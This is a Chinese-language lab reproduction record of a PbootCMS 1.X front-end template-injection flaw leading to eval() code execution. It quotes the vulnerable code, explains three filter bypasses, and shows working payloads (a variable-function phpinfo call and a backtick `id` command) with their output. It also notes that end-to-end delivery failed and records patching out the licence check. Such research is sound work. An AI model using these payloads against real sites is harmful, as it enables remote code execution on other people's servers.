# PbootCMS 1.X 前台模板注入复现记录

> 目标：降版本复现 PbootCMS 历史"未授权前台 RCE"（CVE-2020-19248 系，ParserController 模板注入）
> 环境：Kali 2026 / Nginx / PHP 7.4.33（源码自编译）/ PbootCMS 1.X（GitHub `savalonewang/PbootCMS` 1.X 分支，data 目录 2019-01-15）/ SQLite
> 站点：http://192.168.118.148:83/

---

## 一、结论

| 环节 | 状态 | 说明 |
|---|---|---|
| 目标部署 | ✅ 完成 | 83 端口首页 200，模板渲染正常 |
| 漏洞点存在性 | ✅ 确认 | `apps/home/controller/ParserController.php:2352` 存在 `eval()` |
| `eval` 可执行任意代码 | ✅ 实测成功 | 变量函数 / 反引号两种 payload 均执行成功 |
| 三层过滤绕过 | ✅ 实测成功 | 见第三节 |
| 前台投递 payload | ❌ 未闭环 | 该 1.X 发行版 Kernel 在路由前过滤 GET 参数中的 `{`，且路由分发恒为首页 |

**一句话**：漏洞本体（模板内容进 `eval`）已经打穿到"任意代码执行"，但这份 1.X 发行版的加密 `Kernel.php` 把"前台入口"堵死了，端到端"未授权前台 RCE"差最后一环。

---

## 二、漏洞点代码

`apps/home/controller/ParserController.php`

```php
// 2308 行
public function parserIfLabel($content)
{
    $pattern = '/\{pboot:if\(([^}]+)\)\}([\s\S]*?)\{\/pboot:if\}/';
    ...
    // 2348 行：不允许从外部获取数据
    if (preg_match('/(\$_GET\[)|(\$_POST\[)|(\$_REQUEST\[)|(\$_COOKIE\[)|(\$_SESSION\[)/i', $matches[1][$i])) {
        $danger = true;
    }
    if ($danger) continue;

    // 2352 行：核心执行点
    eval('if(' . $matches[1][$i] . '){$flag="if";}else{$flag="else";}');
```

注入路径：`{pboot:if(<任意 PHP 表达式>)}...{/pboot:if}`，表达式被直接拼进 `eval`。

---

## 三、三层过滤与绕过

`parserIfLabel` 对括号内条件做了三道检查：

| # | 过滤规则 | 拦截效果 | 绕过方法 |
|---|---|---|---|
| 1 | `preg_match_all('/([\w]+)([\\\s]+)?\(/i')` 取函数名，命中 `function_exists()` 或 `eval` 且不在白名单 `date/in_array/explode/implode` 内则丢弃 | `phpinfo()` 被拦 | 用**变量函数**：`$f='phpinfo';$f();`，正则只取到 `f`，`function_exists('f')` 为 false |
| 2 | `/(\$_GET\[)|(\$_POST\[)|.../` 超全局变量黑名单 | 阻断外部取参 | payload 内不出现 `$_GET[` 等 |
| 3 | pattern `/\{pboot:if\(([^}]+)\)\}/` 的 `[^}]+` | 条件内不能有 `}` | payload 内不闭合花括号，用 `//` 注释掉 eval 追加的尾部 |

补充：条件串会先过 `restorePreLabel()` 与 `decode_string()`（`stripcslashes` + `htmlspecialchars_decode`），不做 urldecode，因此 `%7B` 双重编码不可用。

---

## 四、实测结果

验证脚本：`PbootCMS-模板注入-验证脚本.php`（放在站点根目录，用 PHP 7.4 CLI 执行）

```bash
cd /home/kali/pboot141 && /opt/php74/bin/php verify_if.php
```

输出：

```
===== A_variable_function =====
payload: {pboot:if(1);$f='phpinfo';$f();//)}ok{/pboot:if}
--- output ---
side_effect_len=23979          <-- 完整 phpinfo 页面被输出

===== B_backtick_exec =====
payload: {pboot:if(1);echo`id`;//)}ok{/pboot:if}
--- output ---
side_effect_len=229
HIT_CMD: uid=1000(kali)        <-- 系统命令执行成功

===== C_plain_blocked =====
payload: {pboot:if(1);phpinfo();//)}ok{/pboot:if}
--- output ---
side_effect_len=0
returned: {pboot:if(1);phpinfo();//)}ok{/pboot:if}   <-- 被过滤规则 1 拦下，原样返回
```

C 组是对照：直接写 `phpinfo()` 被拦，证明过滤器在工作；A/B 组是绕过后的执行结果。

Web 上下文下执行用户为 `www-data`（CLI 为 `kali`）。

---

## 五、未闭环原因（重要）

1. **Kernel 防注入**：`core/basic/Kernel.php`（加密授权文件）在路由前检查 GET 参数值，含 `{` 即返回 572 字节错误页。实测 `?keyword=%7B...` 同样被拦（PHP 先解码 `$_GET`，Kernel 检查解码后的值），URL 编码绕过无效。
2. **路由分发恒为首页**：该 1.X 快照的路由解析在 PHP 7.4 下可运行，但无论 `/index.php/About/index`、`?p=/home/about/index`、`/about.html` 还是 `url_type=2` 伪静态，最终都渲染 `index.html`；`MessageController::add` 无法从任何 URL 到达（已用文件日志打点确认方法体从未被调用）。
3. **模板缺回显位**：`search.html` 中没有 `{pboot:keyword}` 占位（1.4.1 官方模板有），`ParserController:130` 的 `str_replace('{pboot:keyword}', get('keyword','vars'), $content)` 在此模板下无注入点。

这三条叠加，导致 payload 只能停留在"代码级可执行"，无法经前台 URL 投递。

---

## 六、环境搭建要点（可复用）

| 项 | 值 |
|---|---|
| 源码 | `https://codeload.github.com/savalonewang/PbootCMS/zip/refs/heads/1.X`（9.5MB，免安装，自带 SQLite） |
| 站点根 | `/home/kali/pboot141` |
| DB | `data/#pbootcms.db`（SQLite，需 sudo 读） |
| Nginx | `/etc/nginx/sites-available/pboot141`，`fastcgi_pass unix:/run/php/php74-fpm.sock` |
| PHP | `/opt/php74`（7.4.33 源码编译，含 sqlite3/pdo_sqlite/mbstring/gd/libxml） |
| FPM | `systemctl status php74-fpm`，socket `/run/php/php74-fpm.sock` |
| 必要修复 | `mkdir -p runtime/session && chmod 777`；`data/` 777 |
| 授权绕过 | `core/function/helper.php` 的 `error()` 开头加了 `if (strpos($string,'授权码')!==false) return;` 短路，否则直接报"未匹配到本域名有效授权码" |

PHP 7.4 编译踩坑（供参考）：
- 系统 libxml2 2.12+ 与 PHP 7.4 不兼容 → 先编译 libxml2 2.9.14 到 `/opt/libxml2`，`--with-libxml-dir`
- OpenSSL 3 与 PHP 7.4 不兼容 → `--without-openssl --without-curl`
- GCC 新默认 C23 → `CFLAGS="-O2 -std=gnu17 -w"`
- 缺 gd 会被框架直接拒绝启动（"您的服务器环境不支持gd扩展"）→ `--enable-gd --with-jpeg --with-freetype`

---

## 七、下一步可选方向

1. **换 1.4.1 官方包**：官方 `search.html` 含 `{pboot:keyword}`，且该版本的 Kernel 防注入策略可能更松，是最贴近原 CVE 的复现路径。
2. **换 PbootCMS 2.0.3**：2.x 取消 Kernel 授权，链路为"后台开启留言显示 → 前台留言注入"（半前台），可控性更好。
3. **保留现状作为审计素材**：漏洞点分析 + 三层过滤绕过 + 代码级执行证据已足够支撑一份代码审计报告，只是缺"前台入口"这一环。
